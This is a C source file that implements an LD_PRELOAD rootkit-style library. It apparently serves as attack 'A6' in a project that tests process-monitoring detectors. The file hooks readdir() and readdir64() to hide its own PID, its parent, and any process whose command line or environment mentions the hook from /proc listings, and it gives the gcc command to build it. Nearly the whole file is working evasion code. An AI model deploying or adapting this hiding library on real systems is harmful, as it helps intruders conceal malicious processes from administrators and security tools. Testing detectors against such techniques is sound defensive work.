/*
============================================================================
attacks/a6_hook.c  --  A6: LD_PRELOAD rootkit-style /proc hiding library
Genuinely hooks readdir() and readdir64() via dlsym(RTLD_NEXT, ...).
When a hooked process enumerates /proc (or any directory), any dirent whose
d_name equals the current PID or PPID is skipped, as is any entry whose
/proc/<name>/cmdline OR /proc/<name>/environ references "hook.so" or 
"a6_preload". This makes the attack's own PID invisible to user-space 
/proc scanners such as D1 while leaving all kernel-side records intact for 
D2 (ptrace), D3 (AppArmor) and D5 (eBPF tracepoints).
Compile:
gcc -shared -fPIC -O2 attacks/a6_hook.c -o attacks/hook.so -ldl
============================================================================
*/
#define _GNU_SOURCE
#include <dlfcn.h>
#include <dirent.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>
/* --------------------------------------------------------------------------
Helpers
------------------------------------------------------------------------ */
/* Returns 1 if `name` refers to a numeric PID that we must hide. */
static int name_is_hidden_pid(const char *name)
{
static pid_t mypid = 0;
static pid_t myppid = 0;
if (mypid == 0) {
    mypid = getpid();
    myppid = getppid();
}
/* Must be purely numeric (a PID directory in /proc). */
if (name == NULL || name[0] == '\0')
    return 0;
for (const char *p = name; *p; ++p) {
    if (*p < '0' || *p > '9')
        return 0;
}
pid_t pid = (pid_t)atoi(name);
if (pid == mypid || pid == myppid)
    return 1;
return 0;
}

/* FIX 4: Check both cmdline and environ for attack artifacts */
static int proc_mentions_attack(const char *name, const char *field)
{
char path[256];
if (snprintf(path, sizeof(path), "/proc/%s/%s", name, field) >= (int)sizeof(path))
    return 0;
FILE *f = fopen(path, "rb");
if (!f)
    return 0;
char buf[4096];
size_t n = fread(buf, 1, sizeof(buf) - 1, f);
fclose(f);
if (n == 0)
    return 0;
buf[n] = '\0';
/* Scan the raw blob for artifacts. */
if (strstr(buf, "hook.so") != NULL ||
    strstr(buf, "a6_preload") != NULL)
    return 1;
return 0;
}

/* Decide whether a given dirent entry should be suppressed. */
static int should_hide(const char *d_name)
{
if (name_is_hidden_pid(d_name))
    return 1;
if (proc_mentions_attack(d_name, "cmdline"))
    return 1;
if (proc_mentions_attack(d_name, "environ"))
    return 1;
return 0;
}
/* --------------------------------------------------------------------------
Generic readdir shim shared by readdir() and readdir64().
The real function returns either struct dirent* or struct dirent64*; both
expose d_name at the same offset for our purposes, so we treat the pointer
opaquely and only inspect ((struct dirent *)ret)->d_name.
------------------------------------------------------------------------ */
typedef void *(*readdir_fn)(DIR *);
static void *hooked_readdir(DIR *dir, readdir_fn real)
{
void *ent;
if (!real)
return NULL;
while ((ent = real(dir)) != NULL) {
    struct dirent *d = (struct dirent *)ent;
    if (!should_hide(d->d_name))
        return ent;
    /* else: skip this entry and pull the next one */
}
return NULL;
}
/* --------------------------------------------------------------------------
Exported hooks
------------------------------------------------------------------------ */
struct dirent *readdir(DIR *dir)
{
static readdir_fn real = NULL;
if (!real)
real = (readdir_fn)dlsym(RTLD_NEXT, "readdir");
return (struct dirent *)hooked_readdir(dir, real);
}
struct dirent64 *readdir64(DIR *dir)
{
static readdir_fn real = NULL;
if (!real)
real = (readdir_fn)dlsym(RTLD_NEXT, "readdir64");
return (struct dirent64 *)hooked_readdir(dir, real);
}